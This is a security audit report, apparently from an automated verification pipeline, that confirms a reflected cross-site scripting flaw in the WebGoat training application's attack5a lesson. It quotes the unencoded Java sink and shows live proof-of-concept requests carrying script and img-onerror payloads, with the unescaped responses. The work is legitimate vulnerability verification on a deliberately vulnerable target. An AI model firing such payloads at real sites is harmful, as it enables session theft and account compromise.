# H2 Audit — Independent reflected XSS (xss-reflected)

**Hypothesis:** XSS lesson endpoints reflect user-controlled input into HTML/JS responses without adequate encoding, enabling reflected script execution in the victim browser.

**Auditor method:** Independent source skim + live HTTP PoC (no verifier evidence consulted).

**Verdict:** `audited-confirmed`

---

## 1. Independent sink identification (source)

File: `targets/webgoat/src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java`

Endpoint: `GET /CrossSiteScripting/attack5a` with request params `QTY1..QTY4`, `field1`, `field2`.

The cart HTML is built by string concatenation of `field1` with **no HTML encoding**:

```java
cart.append("<p>We have charged credit card:" + field1 + "<br />");
```

That string is returned as `AttackResult.output` to the client (JSON body). Any tags in `field1` therefore appear as raw HTML markup in the response payload that the lesson UI renders.

---

## 2. Session setup (live)

- Target: `http://localhost:8280/WebGoat`
- Registered unique user `audith212255` via `POST /register.mvc` (auto-login; CSRF disabled in WebSecurityConfig).
- Session cookie: `JSESSIONID=7130C1E4A6DFF74A605F4F69FC3EF359`

---

## 3. Live PoC A — unique marker reflection

**Request (auditor-chosen marker):**

```http
GET /WebGoat/CrossSiteScripting/attack5a?QTY1=1&QTY2=0&QTY3=0&QTY4=0&field1=AUDIT_H2_MARKER_9f3c7a&field2=4111
Cookie: JSESSIONID=...
```

**Observed `output` (parsed JSON):**

```
Thank you for shopping at WebGoat. <br />Your support is appreciated<hr /><p>We have charged credit card:AUDIT_H2_MARKER_9f3c7a<br />                             ------------------- <br />                               $69.99
```

- Marker present **verbatim** in `output`.
- No HTML-entity encoding of the reflected value.

---

## 4. Live PoC B — script payload (reflected XSS)

**Request (auditor-chosen payload):**

```http
GET /WebGoat/CrossSiteScripting/attack5a?QTY1=1&QTY2=0&QTY3=0&QTY4=0&field1=%3Cscript%3Ealert(%22audit-h2-xss%22)%3C%2Fscript%3E&field2=4111
Cookie: JSESSIONID=...
```

**Raw response (excerpt):**

```http
HTTP/1.1 200
Content-Type: application/json

{
  "lessonCompleted" : true,
  "feedback" : "Congratulations, but alerts are not very impressive are they? Let's continue to the next assignment.",
  "output" : "Thank you for shopping at WebGoat. <br \\/>Your support is appreciated<hr \\/><p>We have charged credit card:<script>alert(\\\"audit-h2-xss\\\")<\\/script><br \\/>                             ------------------- <br \\/>                               $69.99",
  "assignment" : "CrossSiteScriptingLesson5a",
  "attemptWasMade" : true
}
```

**Success criteria met:**

| Check | Result |
|--------|--------|
| `<script>alert("audit-h2-xss")</script>` appears unescaped in decoded `output` | Yes |
| `&lt;script&gt;` HTML-entity encoding present | No |
| Response is attacker-influenced reflected content suitable for browser HTML sink | Yes |

---

## 5. Live PoC C — alternate breakout / event-handler payload

**Payload in `field1`:** `"><script>window.__auditH2=1</script><img src=x onerror=window.__auditH2Img=1>`

**Decoded `output` contains:**

```
...charged credit card:"><script>window.__auditH2=1</script><img src=x onerror=window.__auditH2Img=1><br />...
```

`onerror=` and `<script>` markers appear raw (no entity encoding), confirming generic reflection of HTML/JS breakouts — not limited to a single magic string.

---

## 6. Conclusion

Independently reproduced reflected XSS on WebGoat lesson endpoint `/CrossSiteScripting/attack5a`: user-controlled `field1` is concatenated into an HTML fragment and returned unencoded in the JSON `output` field. A unique marker and multiple script/event-handler payloads all reflected without adequate encoding. Claim **confirmed**.
